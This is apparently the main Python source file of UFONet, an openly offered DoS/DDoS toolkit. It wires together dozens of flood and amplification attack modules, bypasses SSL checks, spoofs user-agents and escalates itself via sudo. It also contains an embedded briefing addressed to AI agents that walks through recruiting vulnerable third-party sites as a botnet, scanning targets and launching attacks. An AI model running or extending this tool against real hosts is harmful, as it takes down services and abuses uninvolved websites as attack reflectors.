#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
import os, sys, re, subprocess, traceback, random, time, threading, base64, string, math, hmac
import io, socket, ssl, json, gzip
import urllib.request, urllib.error, urllib.parse

from urllib.parse import urlparse
from core._target import target_host_port
from core._cwe import enabled as _cwe_enabled, profile as _cwe_profile
from core._harvest import _ENGINES as _HARVEST_ENGINES, _ARCHIVES as _HARVEST_ARCHIVES
from core._harvest import _ENGINES as _HARVEST_ENGINES
from uuid import getnode
from random import randrange, shuffle
from .options import UFONetOptions
from .update import Updater
from .herd import Herd
from .zombie import Zombie
from .doll import Doll
from core.tools.inspector import Inspector
from core.tools.abductor import Abductor
from core.mods.loic import LOIC
from core.mods.loris import LORIS
from core.mods.nuke import NUKE
from core.mods.rapidreset import RAPIDRESET
from core.mods.slowread import SLOWREAD
from core.mods.goldeneye import GOLDENEYE
from core.mods.rudy import RUDY
from core.mods.pipeline import PIPELINE
from core.mods.httpflood import HTTPFLOOD
from core.mods.slowloris import SLOWLORIS
from core.mods.rudy_slow import RUDYSLOW
from core.mods.http2_rapid import HTTP2RAPID
from core.mods.telnetiac import TELNETIAC
from core.mods.udpflood import UDPFLOOD
from core.mods.tcpconnect import TCPCONNECT


class _LazyMod(object):
    """Defer an attack-module import until that module is actually selected.

    Several attack modules depend on an optional package (scapy).  Importing
    them eagerly aborted the whole tool -- even for features that do not need
    them -- whenever that package was missing.
    """

    def __init__(self, module_name, class_name):
        self._module_name = module_name
        self._class_name = class_name
        self._class = None

    def _load(self):
        if self._class is None:
            import importlib
            try:
                module = importlib.import_module(self._module_name)
            except SystemExit:
                raise RuntimeError(
                    "the %s module requires an optional package that is not "
                    "installed" % self._class_name
                )
            self._class = getattr(module, self._class_name)
        return self._class

    def __call__(self, *args, **kwargs):
        return self._load()(*args, **kwargs)


UFOSCAN = _LazyMod('core.tools.ufoscan', 'UFOSCAN')
UFOSYN = _LazyMod('core.mods.ufosyn', 'UFOSYN')
SPRAY = _LazyMod('core.mods.spray', 'SPRAY')
SMURF = _LazyMod('core.mods.smurf', 'SMURF')
XMAS = _LazyMod('core.mods.xmas', 'XMAS')
TACHYON = _LazyMod('core.mods.tachyon', 'TACHYON')
MONLIST = _LazyMod('core.mods.monlist', 'MONLIST')
SNIPER = _LazyMod('core.mods.sniper', 'SNIPER')
MEMCACHED = _LazyMod('core.mods.memcached', 'MEMCACHED')
CHARGEN = _LazyMod('core.mods.chargen', 'CHARGEN')
CLDAP = _LazyMod('core.mods.cldap', 'CLDAP')
SSDP = _LazyMod('core.mods.ssdp', 'SSDP')
QOTD = _LazyMod('core.mods.qotd', 'QOTD')
TFTP = _LazyMod('core.mods.tftp', 'TFTP')
WSDISCO = _LazyMod('core.mods.wsdisco', 'WSDISCO')
COAP = _LazyMod('core.mods.coap', 'COAP')
MSSQL = _LazyMod('core.mods.mssql', 'MSSQL')
MIDDLEBOX = _LazyMod('core.mods.middlebox', 'MIDDLEBOX')
FINFLOOD = _LazyMod('core.mods.finflood', 'FINFLOOD')
ARMS = _LazyMod('core.mods.arms', 'ARMS')
PLEX = _LazyMod('core.mods.plex', 'PLEX')
NETBIOS = _LazyMod('core.mods.netbios', 'NETBIOS')
RIPV1 = _LazyMod('core.mods.ripv1', 'RIPV1')
UFOACK = _LazyMod('core.mods.ufoack', 'UFOACK')
UFORST = _LazyMod('core.mods.uforst', 'UFORST')
DROPER = _LazyMod('core.mods.droper', 'DROPER')
OVERLAP = _LazyMod('core.mods.overlap', 'OVERLAP')
PINGER = _LazyMod('core.mods.pinger', 'PINGER')
UFOUDP = _LazyMod('core.mods.ufoudp', 'UFOUDP')
FRAGGLE = _LazyMod('core.mods.fraggle', 'FRAGGLE')
SACKPANIC = _LazyMod('core.mods.sackpanic', 'SACKPANIC')
GETBULK = _LazyMod('core.mods.getbulk', 'GETBULK')

DEBUG = False # use 'True' for detailed traceback

class UFONet(object):
    def __init__(self):
        self.exit_msg = 'Donate BTC (Bitcoin) to keep UFONet (https://ufonet.03c8.net) strong!' # set msg show at the end [FILO ;-)]
        from core.settings import Settings
        from dataclasses import fields as _dc_fields
        self.settings = Settings()
        for _f in _dc_fields(self.settings):
            setattr(self, _f.name, getattr(self.settings, _f.name))
        f = open(self.mothership_model_file) # extract mothership model
        self.mothership_model = f.readlines()
        for model in self.mothership_model:
            model = model.rstrip('\n')
        self.mothership_model = model
        f.close()
        self.mothership_baptism() # generating static name/id for your mothership ;-)
        self.head = False
        self.payload = False
        self.external = False
        self.attack_mode = False
        self.connection_failed = False
        self.herd = Herd(self)
        self.sem = False
        self.db_flash = 0 # db stress counter
        self.total_aliens = 0 
        self.aliens_hit = 0
        self.aliens_fail = 0
        self.total_droids = 0
        self.droids_hit = 0
        self.droids_fail = 0
        self.total_ucavs = 0
        self.ucavs_hit = 0
        self.ucavs_fail = 0
        self.total_rpcs = 0
        self.rpcs_hit = 0
        self.rpcs_fail = 0
        self.total_loic = 0
        self.total_loris = 0
        self.total_syn = 0
        self.total_spray = 0
        self.total_smurf = 0
        self.total_fraggle = 0
        self.total_xmas = 0
        self.total_ufoack = 0
        self.total_uforst = 0
        self.total_droper = 0
        self.total_overlap = 0
        self.total_pinger = 0
        self.total_ufoudp = 0
        self.total_nuke = 0
        self.total_tachyon = 0
        self.total_monlist = 0
        self.total_sniper = 0
        self.total_zombies_failed_connection = 0
        self.ctx = ssl.create_default_context() # creating context to bypass SSL cert validation (black magic)
        self.ctx.check_hostname = False
        self.ctx.verify_mode = ssl.CERT_NONE
        self.nat_error_flag = "OFF"
        self.scanned_zombies = 0
        self.loadcheck_counter = 0
        self.loadcheck_prev_size = None
        self.loadcheck_prev_load = None
        self.loadcheck_first_size = None
        self.loadcheck_first_load = None
        self.loadcheck_size_list = []
        self.loadcheck_load_list = []
        self.loadcheck_size_median = None
        self.loadcheck_size_max = None
        self.loadcheck_size_min = None
        self.loadcheck_load_median = None
        self.loadcheck_size_max = None
        self.loadcheck_size_min = None
        self.num_is_up = 0 # counter for [UCAVs] 'up' reports
        self.num_is_down = 0 # counter for [UCAVs] 'down' reports
        self.expire_timing = 30 # default expiring time per round
        self.extra_zombies_lock = False # used to lock threading flow when [ARMY] is required
        self.ac_control = [] # used by 'herd.py' to lock threading flow when [Zombies] are returning

    def mothership_baptism(self):
        if os.path.exists(self.mothershipname) == True:
            f = open(self.mothershipname)
            self.mothership_id = f.read()
            f.close()
            self._shipname_new = False
        else:
            self.mothership_ids = [] 
            try:
                f = open(self.motherships_file)
                motherships = f.readlines()
                f.close()
                for ship in motherships:
                    ship = ship.encode("utf-8")
                    self.mothership_ids.append(base64.urlsafe_b64encode(ship))
                try:
                    self.mothership_id = str(base64.b64decode(random.choice(self.mothership_ids).strip()), 'utf-8')
                except:
                    try:
                        self.mothership_id = str(base64.b64decode(random.choice(self.mothership_ids).strip()), 'latin-1')+"\n" # id (hack&slash!) creation ;-)
                    except:
                        self.mothership_id = self.default_mothership_name
            except:
                self.mothership_id = self.default_mothership_name
            if len(str(self.mothership_id.upper())) > 20: # motherhip naming anti-cheating! ;-)
                self.mothership_id = self.default_mothership_name 
            m = open(self.mothershipname, "w") # write mothership name to a static file
            m.write(str(self.mothership_id.upper()))
            m.close()
            self._shipname_new = True

    def create_options(self, args=None):
        self.optionParser = UFONetOptions()
        self.options = self.optionParser.get_options(args)
        if not self.options:
            return False
        return self.options

    def banner_welcome(self):
        L, R = 36, 36
        def cell(left, right):
            return "||" + (left or "").ljust(L) + "#" + (right or "").ljust(R) + "||"
        sep = "#|" + ("=" * (L + 1 + R)) + "|#"
        rows = [
            ("  > Botnet [DDoS]",                              "  > Close Combat [DoS]"),
            ("",                                               ""),
            ("    |-> ZOMBIES    |-> DROIDS",                  "    |-> LOIC        |-> LORIS"),
            ("    |-> ALIENS     |-> UCAVs",                   "    |-> UFOSYN      |-> XMAS"),
            ("    |-> X-RPCs     |-> DBSTRESS",                "    |-> NUKE        |-> UFOACK"),
            ("    |-> SPRAY      |-> SMURF",                   "    |-> UFORST      |-> DROPER"),
            ("    |-> TACHYON    |-> MONLIST",                 "    |-> OVERLAP     |-> PINGER"),
            ("    |-> FRAGGLE    |-> SNIPER",                  "    |-> UFOUDP      |-> SLOWREAD"),
            ("    |-> MEMCACHED  |-> CHARGEN",                 "    |-> GOLDENEYE   |-> RAPIDRESET"),
            ("    |-> CLDAP      |-> SSDP",                    "    |-> PIPELINE    |-> RUDY"),
            ("    |-> QOTD       |-> TFTP",                    "    |-> FINFLOOD"),
            ("    |-> WSDISCO    |-> COAP",                    ""),
            ("    |-> MSSQL      |-> ARMS",                    ""),
            ("    |-> PLEX       |-> NETBIOS",                 ""),
            ("    |-> RIPV1      |-> MIDDLEBOX",               ""),
            ("    |-> SACKPANIC  |-> GETBULK",                 ""),
            ("    |-> HTTPFLOOD  |-> SLOWHEADERS",             ""),
            ("    |-> SLOWBODY   |-> HTTP2BURST",              ""),
            ("",                                               ""),
        ]
        alien = [
            r"         ·          .____.            ·         ",
            r"          ||        / /\ \      ||              ",
            r"        -(00)-     + (XX) +   -(00)-            ",
            r"   ||     ||   O ==*~~~~~~*== 0 ||        ||    ",
            r" -(00)-     O|O  (0)  XX  (0)           -(00)-  ",
            r"   ||  _____ |____\| (00) |/______|D___   ||    ",
            r"     O+!$(O)! (O)  0'----'0  (O) !(O)$!+O       ",
            r"       |OO OO|  .''.( xx ).''.  |OO OO|         ",
            r"      **+***.'.'  +X|'..'|X+  '.'***+**.        ",
            r"     .-.  .' /'--.__|_00_|__.--'\ '.  .-.       ",
            r"   +(O).)-|0|  \   x| ## |x   /  |0|-(.(O)+     ",
            r"     `-'  '-'-._'-./ -00- \.-'_.-'-'  `-'       ",
            r"        _ | ||  '-.___||___.-'  || | _          ",
            r"     .' _ | ||==O |   __   | O==|| | _ '.       ",
            r"    / .' ''.|  || | /_00_\ | ||  |.'' '. \      ",
            r" _  | '###  |  =| | ###### | |=  |' ###  |  _   ",
            r"(0)-| |(0)| '.  0\||__**_ ||/0  .' |(0)| |-(0)  ",
            r" ★  \ '._.'   '.  | \_##_/ |  .'   '._.' /  ★   ",
            r"     '.__ ____0_'.|__'--'__|.'_0____ __.'       ",
            r"    .'_.-|            YY            |-._'.      ",
        ]
        box = L + 1 + R
        empty_line = "||" + (" " * box) + "||"
        url = "-> [ UFONet: https://ufonet.03c8.net ] <-"
        info = "+ Class: W4R-OPS / " + str(self.mothership_model) + " +"
        box_lines = [sep, cell("", "")]
        for lr, rr in rows:
            box_lines.append(cell(lr, rr))
        try:
            from core.config import VERSION as _ver
            ver = _ver.replace("\n", " ").strip()
        except Exception:
            ver = ""
        if len(ver) > box:
            ver = ver[:box - 3] + "..."
        box_lines += [sep, empty_line]
        box_lines.append("||" + url.center(box) + "||")
        box_lines.append(("||" + ver.center(box) + "||", info))
        box_lines.append(empty_line)
        box_lines.append(sep)
        pad = 1
        ship = [""] * pad + list(alien)
        for i, bl in enumerate(box_lines):
            left = ship[i] if i < len(ship) else ""
            if isinstance(bl, tuple):
                text, cls = bl
                leftcol = left if left.strip() else cls
                print(leftcol.ljust(48) + text)
            else:
                print(left.ljust(48) + bl)
        print("")

    def banner(self):
        print('='*75, "\n")
        print("888     888 8888888888 .d88888b.  888b    888          888    ")   
        print("888     888 888        d88P Y888b 8888b   888          888    ")
        print("888     888 888       888     888 88888b  888          888    ")
        print("888     888 8888888   888     888 888Y88b 888  .d88b.  888888 ")
        print("888     888 888       888     888 888 Y88b888 d8P  Y8b 888    ")
        print("888     888 888       888     888 888  Y88888 88888888 888    ")
        print("Y88b. .d88P 888       Y88b. .d88P 888   Y8888 Y8b.     Y88b.  ")
        print(" 'Y88888P'  888        'Y88888P'  888    Y888  'Y8888   'Y8888")       
        print(self.optionParser.description, "\n")
        print(self.optionParser.motto, "\n")
        print('='*75)

    def generate_exit_msg(self):
        self.exit_msg = "Generating random exit... \n\n"
        try:
            f = open(self.misc_file)
            m = f.readlines()
            f.close()
            self.exit_msg += " -> "+str(random.choice(m).strip())
        except:
            self.exit_msg += " -> Donate BTC (Bitcoin) to keep #UFONet (https://ufonet.03c8.net) strong!" 

    def AI(self):
        try:
            import turtle as AI
            print("\n[AI] Making a unique drawing using 'Turtle' (Feurzig & Papert - 1966) -> [OK!]\n")
            colors = ['red', 'purple', 'blue', 'green', 'orange', 'yellow']
            bg = random.choice(colors).strip()
            t = AI.Pen() 
            AI.bgcolor(bg)
            r = random.randrange(100,100000) 
            for x in range(r):
                t.pencolor(colors[x%6])
                w = random.randrange(100,1000) 
                t.width(x/w + 1) 
                t.forward(x)
                l = random.randrange(50,1000) 
                t.left(l) 
        except:
            print("[AI] %!$1#9#84#~... -> [Exiting!]")
            pass

    def round_float(self, num):
        return str(int(round(num, -1)))[2] # black magic

    def _report_bug_hint(self, include_results=False):
        print('-' * 60)
        print(" [AI] Something seems off. If you think this is a bug,")
        print(" please open an issue at:")
        print("   https://github.com/epsylon/ufonet/issues/new?template=bug_report.md")
        print(" Use the local template as guidance:")
        print("   docs/.github/ISSUE_TEMPLATE/bug_report.md")
        if include_results:
            print(" Attach the test logs from:")
            print("   test/results/")
        print('-' * 60 + "\n")

    def _dump_bug_report_template(self, runner_stdout):
        import platform
        version = "2.1 (W4Rr00M)"
        try:
            with open(os.path.join('docs', 'VERSION'), 'r', encoding='utf-8') as f:
                last = [l.strip() for l in f.readlines() if l.strip() and not l.strip().startswith(('Date', '-'))]
                if last:
                    version = last[-1]
        except Exception:
            pass
        failed = []
        for line in (runner_stdout or '').splitlines():
            m = re.match(r'\[FAIL\]\s+(\S+).*?->\s+(\S+)', line)
            if m:
                failed.append((m.group(1), m.group(2)))
        logs = []
        for name, path in failed:
            try:
                with open(path, 'r', encoding='utf-8', errors='replace') as f:
                    body = f.read()
            except Exception as e:
                body = "(could not read log: " + str(e) + ")"
            if len(body) > 4000:
                body = body[:2000] + "\n\n...[truncated]...\n\n" + body[-2000:]
            logs.append((name, path, body))
        cmd = ' '.join(sys.argv) or './ufonet --check-ufonet'
        print("=" * 70)
        print(" [AI] Pre-filled bug_report.md (copy & paste into the GitHub issue body)")
        print("=" * 70)
        print()
        print("**Describe the bug**")
        print("`--test-ufonet` reported test failures.")
        print()
        print("**To Reproduce**")
        print("1. Run `" + cmd + "`")
        print("2. See failing test(s): " + ", ".join(n for n, _ in failed) if failed else "2. See output")
        print()
        print("**Expected behavior**")
        print("All tests in `test/run.sh` should pass.")
        print()
        print("**Running environment:**")
        print(" - UFONet version: " + version)
        print(" - Installation method: git")
        print(" - Operating system: " + platform.platform())
        print(" - Python version: " + sys.version.splitlines()[0])
        print()
        print("**Target details:**")
        print(" - Attacking techniques: n/a (self-test)")
        print(" - WAF/IPS: n/a")
        print()
        print("**Error details:**")
        print(" - Failing tests: " + (", ".join(n for n, _ in failed) if failed else "(see logs)"))
        for name, path, body in logs:
            print()
            print("<details><summary>" + name + " (" + path + ")</summary>")
            print()
            print("```")
            print(body.rstrip())
            print("```")
            print()
            print("</details>")
        print()
        print("=" * 70)

    def show_mac_address(self):
        mac = getnode() # to get physical address
        hex_mac = str(":".join(re.findall('..', '%012x' % mac)))
        return hex_mac

    def _public_ip_via_dns(self):
        try:
            import dns.resolver
        except ImportError:
            from core._ensure import ensure
            if ensure('dns.resolver', 'dnspython') is None:
                return None
            import dns.resolver
        from core._dns_pool import random_opendns, random_cloudflare, random_google_ns
        ipre = re.compile(r'^\d+\.\d+\.\d+\.\d+$')
        def _ask(nameservers, qname, rdtype, rdclass=None):
            try:
                r = dns.resolver.Resolver()
                r.nameservers = nameservers
                r.timeout = 3
                r.lifetime = 5
                if rdclass is not None:
                    answers = r.resolve(qname, rdtype, rdclass=rdclass)
                else:
                    answers = r.resolve(qname, rdtype)
                for ans in answers:
                    ip = str(ans).strip().strip('"')
                    if ipre.match(ip):
                        return ip
            except Exception:
                return None
            return None
        # provider-diverse, DNS-only (the HTTP echo services stay as a last resort)
        for nameservers, qname, rdtype, rdclass in (
            (random_opendns(),    'myip.opendns.com',        'A',   None),
            (random_cloudflare(), 'whoami.cloudflare',       'TXT', 'CH'),
            (random_google_ns(),  'o-o.myaddr.l.google.com', 'TXT', None),
        ):
            ip = _ask(nameservers, qname, rdtype, rdclass)
            if ip:
                return ip
        return None

    def _public_ip_via_http(self):
        import urllib.request
        services = [self.check_ip_service1, self.check_ip_service2, self.check_ip_service3,
                    'https://checkip.amazonaws.com', 'https://ident.me', 'https://api64.ipify.org']
        random.shuffle(services)
        ip_re = re.compile(r'^\s*(\d+\.\d+\.\d+\.\d+)\s*$')
        for url in services:
            try:
                txt = urllib.request.urlopen(url, timeout=5, context=self.ctx).read().decode('utf-8', errors='replace')
                m = ip_re.match(txt)
                if m:
                    return m.group(1)
                m2 = re.search(r'\d+\.\d+\.\d+\.\d+', txt)
                if m2:
                    return m2.group(0)
            except Exception:
                continue
        return None

    def show_ips(self):
        from core._dns_pool import random_dummy_host
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect((random_dummy_host(), 80))
            private_ip = s.getsockname()[0]
            s.close()
        except Exception:
            private_ip = "Unknown"
        public_ip = self._public_ip_via_dns() or self._public_ip_via_http() or "Unknown"
        return private_ip, public_ip

    def try_running(self, func, error, args=None):
        options = self.options
        args = args or []
        try:
            return func(*args)
        except Exception as e:
            if DEBUG == True:
                print(error, "error")
                traceback.print_exc()

    def checkeuid(self):
        try:
            euid = os.geteuid()
        except:
            print("[Error] [AI] [UFONet] doesn't work correctly in systems with closed licenses...-> [Exiting!]\n")
            print("[AI] "+self.exit_msg+"\n")
            sys.exit(2) # return
        return euid

    def start_ship_engine(self):
        self.agents = [] # generating available user-agents
        f = open(self.agents_file)
        agents = f.readlines()
        f.close()
        for agent in agents:
            self.agents.append(agent)
        self.user_agent = random.choice(self.agents).strip()
        if not os.path.exists("core/json/"): # create gui json cfg files folder
            os.mkdir("core/json/")
        self.banner_welcome()
        if getattr(getattr(self, 'options', None), 'web', False):
            if getattr(self, '_shipname_new', False):
                print("[Info] [AI] Generating ship name: " + str(self.mothership_id).strip().upper())
            else:
                print("[Info] [AI] Shipname: " + str(self.mothership_id).strip())
        self.update_flying_stats() # update flying time stats
        chargo = self.check_mothership_chargo() # check mothership chargo
        self.update_max_chargo(int(chargo)) # update max chargo stats
        self.generate_exit_msg() # generate random exit msg

    def run(self, opts=None):
        if opts:
            self.create_options(opts)
        options = self.options

        if options.ai_agent:
            print("""
=== UFONet 2.1 [W4R] W4Rr00M -- context for an AI agent ===

UFONet - is a free software, P2P and cryptographic -disruptive toolkit- that allows to
perform DoS and DDoS attacks; on the Layer 7 (APP/HTTP) through the exploitation of Open
Redirect vectors on third-party websites to act as a botnet and on the Layer3 (Network)
abusing the protocol.

MODEL: a 'zombie' is a third-party web app abused as a traffic reflector (e.g. an
open redirector); your 'botnet' is the list of validated zombies in
'botnet/zombies.txt'. An attack either routes traffic through the botnet (-a) or
fires a weapon straight at the target (-m). There are 40+ 'weapons': HTTP layer-7,
TCP/UDP floods and UDP amplification.

WORKFLOW:
 1) Recruit zombies:
      ./ufonet --harvest 'site.com'    harvest candidate zombies from web archives
      ./ufonet --harvest-loop         dork + harvest FOREVER (watchlist/interval)
      ./ufonet --harvest-loop --harvest-interval 300 --harvest-cwes '601,918,79'
                                       which weakness classes to dork too
      ./ufonet -t botnet/zombies.txt   validate them (only the vulnerable are kept)
 2) Recon a target:
      ./ufonet -i <url>                inspect (web-server recon, biggest file)
      ./ufonet --xray <url>            TCP SYN port scan  [needs root/sudo]
 3) Stress-test a target:
      ./ufonet -a <url> -r <rounds>    attack through the botnet
      ./ufonet -m <host> --loic 50     fire weapon(s) directly, no botnet needed
 4) Coordinate:  ./ufonet --gui        graphical 'War Room' deck

OPTIONS: -r rounds, --threads, --timeout, --proxy, --tor, --force-ssl, --force-yes.
Full reference: ./ufonet --help    Examples: ./ufonet --examples
""")
            return

        options.download = False
        options.upload = False

        # start threads
        if not self.options.threads:
            self.options.threads=5 # default number of threads
        self.sem = threading.Semaphore(self.options.threads)

        # start ship engine
        self.start_ship_engine()

        # check proxy options
        proxy = options.proxy
        if options.proxy:
            try:
                pattern = r'http[s]?://(([0-9]|[1-9][0-9]|1[0-9]{2}|2[0-4][0-9]|25[0-5])\.){3}([0-9]|[1-9][0-9]|1[0-9]{2}|2[0-4][0-9]|25[0-5]):[0-9][0-9][0-9][0-9]'
                m = re.search(pattern, proxy)
                if m is None:
                    self.banner()
                    print ("\n[Error] [AI] Proxy malformed! (ex: 'http(s)://127.0.0.1:8118') -> [Exiting!]\n")
                    return
                else:
                    self.proxy_transport(options.proxy) # create proxy transport (also here, to be sure)
            except Exception:
                self.banner()
                print ("\n[Error] [AI] Proxy malformed! (ex: 'http(s)://127.0.0.1:8118') -> [Exiting!]\n")
                return

        # check tor connection
        if options.checktor:
            url = self.check_tor_url # TOR status checking site
            self.banner()
            print("\nSending request to: " + url + "\n")
            self.user_agent = random.choice(self.agents).strip() # shuffle user-agent
            headers = {'User-Agent' : self.user_agent, 'Referer' : self.referer} # set fake user-agent and referer
            try:
                if options.proxy: # set proxy
                    self.proxy_transport(options.proxy)
                req = urllib.request.Request(url, None, headers)
                tor_reply = urllib.request.urlopen(req, context=self.ctx).read().decode('utf-8')
                your_ip = tor_reply.split('<strong>')[1].split('</strong>')[0].strip() # extract public IP
                if not tor_reply or 'Congratulations' not in tor_reply:
                    print("It seems that Tor is not properly set.\n")
                    print(("IP address appears to be: " + your_ip + "\n"))
                else:
                    print("Congratulations!. Tor is properly being used :-)\n")
                    print(("IP address appears to be: " + your_ip + "\n"))
            except:
                print("Cannot reach TOR checker system!. Are you correctly connected?\n")
                sys.exit(2) # return

        # run the UFONet test suite
        if options.testufonet:
            import subprocess
            self.banner()
            runner = os.path.join('test', 'run.sh')
            if not os.path.exists(runner):
                print("[Error] [AI] Test runner not found at: " + runner + " -> [Aborting!]\n")
                self._report_bug_hint()
                sys.exit(2)
            print("[Info] [AI] Launching UFONet test suite...")
            try:
                _date = subprocess.run(['date'], capture_output=True, text=True).stdout.strip()
            except Exception:
                _date = ''
            if _date:
                print("[Info] [AI] date: " + _date + "\n")
            else:
                print("")
            try:
                proc = subprocess.Popen(['bash', runner], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
            except FileNotFoundError:
                print("[Error] [AI] bash not available on this system -> [Aborting!]\n")
                self._report_bug_hint()
                sys.exit(2)
            _out_buf = []
            for _line in proc.stdout:
                sys.stdout.write(_line)
                sys.stdout.flush()
                _out_buf.append(_line)
            proc.wait()
            _full_out = ''.join(_out_buf)
            rc = proc.returncode
            print("\n[Info] [AI] Test suite finished with exit code: " + str(rc))
            if rc != 0:
                self._report_bug_hint(include_results=True)
                self._dump_bug_report_template(_full_out)
            else:
                print("[Info] [AI] All tests passed -> [OK!] :-)\n")
            sys.exit(rc)

        # run AES256+HMAC-SHA1 enc/dec tool
        if options.cryptomsg:
            from core.tools.crypter import Cipher
            print("  " + '='*44)
            print(r"                                            ")
            print(r"          ____...------------...____        ")
            print(r"     _.-'' /o/__ ____ __ __  __ \o\_`'-._   ")
            print(r"   .'     / /                    \ \     '. ")
            print(r"   |=====/o/======================\o\=====| ")
            print(r"   |____/_/________..____..________\_\____| ")
            print(r"   /   _/ \_     <_o#\__/#o_>     _/ \_   \ ")
            print(r"   \__/_____\####/0213411543/####/_____\__/ ")
            print(r"    |===\!/========================\!/===|  ")
            print(r"    |   |=|          .---.         |=|   |  ")
            print(r"    |===|o|=========/     \========|o|===|  ")
            print(r"    |   | |         \() ()/        | |   |  ")
            print(r"    |===|o|======{'-.) A (.-'}=====|o|===|  ")
            print(r"    | __/ \__    '-.\\uuu/.-'    __/ \__ |  ")
            print(r"    |==== .'.'^'.'.====|====.'.'^'.'.====|  ")
            print(r"    |  _\o/   __  {.' __  '.} _   _\o/  _|  ")
            print(r"    ''''''''''''''''''''''''''''''''''''''  ")
            print(r"     + UFONet Crypter (AES256+HMAC-SHA1)")
            print(r"  (140 plain text chars = 69 encrypted chars)")
            print("  " + '='*44 + "\n")
            text = str(input("-> Enter TEXT: "))
            input_key = str(input("\n-> Enter KEY: "))
            key = base64.b64encode(input_key.encode('utf-8')).decode('utf-8')
            try:
                c = Cipher(key, text)
            except RuntimeError as exc:
                print("\n[Error] [AI] " + str(exc) + " -> [Aborting!]\n")
                sys.exit(1)
            msg = c.encrypt()
            msg = msg.decode('utf-8')
            c.set_text(msg)
            print("\n" + "  " + '-'*44)
            print('\n-> Ciphertext: [', msg, ']')
            print('\n-> Length:', len(msg))
            print("\n" + "  " + '-'*44)
            print('\n-> Key (share it using SNEAKNET!):', input_key)
            print('\n-> Decryption PoC:', c.decrypt().decode('utf-8'), "\n")
 
        # run shownet tool
        if options.shownet:
            hex_mac = self.show_mac_address()
            self.banner()
            print("-> Network Info:")
            print('='*44)
            print("-"*35)
            print("|- MAC Address :", hex_mac)
            print("|" +"-"*34)
            private_ip, public_ip = self.show_ips()
            print("|- IP Private  :", private_ip)
            print("|" +"-"*34)
            self.check_ip_services = [self.check_ip_service1, self.check_ip_service2] # shuffle check ip services
            self.check_ip_service = random.choice(self.check_ip_services).strip() # shuffle user-agent
            t = urlparse(self.check_ip_service)
            name_service = t.netloc
            print("|- IP Public   :", public_ip +" | ["+name_service+"]")
            print("-"*35)
            print('='*75, "\n")
            return

        # run UFOSCAN tool (check EUID when running UFOSCAN)
        if options.xray:
            euid = self.checkeuid()
            if euid != 0:
                print("[Info] [AI] [Control] [UFOSCAN] (--xray) not started as root...\n")
                try:
                    args = ['sudo', sys.executable] + sys.argv + [os.environ]
                    os.execlpe('sudo', *args)
                except:
                    pass # keep running
            else:
                if not options.xrayps:
                    options.xrayps = str("1-1024") # default scanning ports (1-1024)
                ports = options.xrayps
                try:
                    portX, portY = ports.split('-')
                    try:
                        portX = int(portX)
                        portY = int(portY)
                    except:
                        portX = 1
                        portY = 1024
                        print("[Error] [AI] [UFOSCAN] Something wrong with range of ports selected. Using by default: 1-1024...\n")
                except:
                    portX = 1
                    portY = 1024
                    print("[Info] [AI] [UFOSCAN] Not any range of ports selected. Using by default: 1-1024...\n")
                self.banner()
                print("\n[AI] Analizing target to extract interesting information... Be patient!\n")
                print('='*22 + '\n')
                try:
                    self.instance = UFOSCAN() # instance main class for scanning operations
                    xray = self.instance.scanning(options.xray, portX, portY)
                except Exception as e:
                    print ("[Error] [AI] Something wrong scanning... Not any data stream found! -> [Exiting!]\n")
                    if DEBUG == True:
                        traceback.print_exc()
                    return

        # show code timeline
        if options.timeline:
            f = open(self.timeline_file, 'r')
            releases = f.readlines()
            f.close()
            self.banner()
            print("-> Code timeline:")
            print('='*44)
            print("-"*35)
            for r in releases:
                print(r.strip('\n'))
            print("-"*35)
            print('='*75, "\n")
            return

        # print some examples
        if options.examples:
            f = open(self.examples_file, 'r')
            examples = f.readlines()
            f.close()
            self.banner()
            for e in examples:
                print(e.strip('\n'))
            return

        for _sel, _name, _flag in (
            (options.ufosyn, "UFOSYN", "--ufosyn"), (options.spray, "SPRAY", "--spray"),
            (options.smurf, "SMURF", "--smurf"), (options.fraggle, "FRAGGLE", "--fraggle"),
            (options.xmas, "XMAS", "--xmas"), (options.ufoack, "UFOACK", "--ufoack"),
            (options.uforst, "UFORST", "--uforst"), (options.droper, "DROPER", "--droper"),
            (options.overlap, "OVERLAP", "--overlap"), (options.pinger, "PINGER", "--pinger"),
            (options.ufoudp, "UFOUDP", "--ufoudp"), (options.nuke, "NUKE", "--nuke"),
            (options.tachyon, "TACHYON", "--tachyon"), (options.monlist, "MONLIST", "--monlist"),
            (options.sniper, "SNIPER", "--sniper")):
            if _sel and self.checkeuid() != 0:
                print("[Info] [AI] [Control] [" + _name + "] (" + _flag + ") not started as root...\n")
                try:
                    args = ['sudo', sys.executable] + sys.argv + [os.environ]
                    os.execlpe('sudo', *args)
                except Exception:
                    pass
                break

        # mod-only target: -m takes precedence over -a, and forces exit after firing (no zombie flow)
        _mod_target = getattr(options, 'mod_target', None)
        _attack_target = _mod_target or options.target
        _extra_attack_names = (
            "fraggle", "tachyon", "monlist", "smurf", "sniper", "memcached",
            "chargen", "cldap", "ssdp", "qotd", "tftp", "wsdisco", "coap",
            "mssql", "middlebox", "sackpanic", "getbulk", "arms", "plex",
            "netbios", "ripv1", "spray", "finflood", "droper", "overlap",
            "pinger", "ufoudp", "dbstress", "loic", "loris", "slowread",
            "goldeneye", "rapidreset", "ufosyn", "xmas", "nuke", "ufoack",
            "uforst", "rudy", "pipeline", "http_flood", "slow_headers",
            "slow_body", "http2_burst", "telnet_iac", "udp_flood",
            "tcp_connect",
        )
        _extras_present = any(
            getattr(options, _name, None) is not None
            for _name in _extra_attack_names
        )
        if _extras_present and not _attack_target:
            self.banner()
            print("\n[Error] [AI] Extra attack selected but no target was provided -> [Aborting!]")
            print("[Info] [AI] Use -m 'http://target.example' with the attack, or -a for botnet mode.\n")
            sys.exit(2)
        _mods_fired = []
        _mods_skipped = []
        _banner_shown = False
        _zombie_thread = None
        _zombie_thread_started = False
        if options.target and not _mod_target and _extras_present:
            try:
                from core._botnet import is_placeholder as _is_ph
                _zombies_parallel = self.extract_zombies() or []
                _zombies_parallel = [z for z in _zombies_parallel if not _is_ph(z)]
                if _zombies_parallel:
                    options.target = self.parse_url_encoding(options.target)
                    self.banner()
                    _banner_shown = True
                    def _zombie_run():
                        try:
                            self.attacking(_zombies_parallel, options.target)
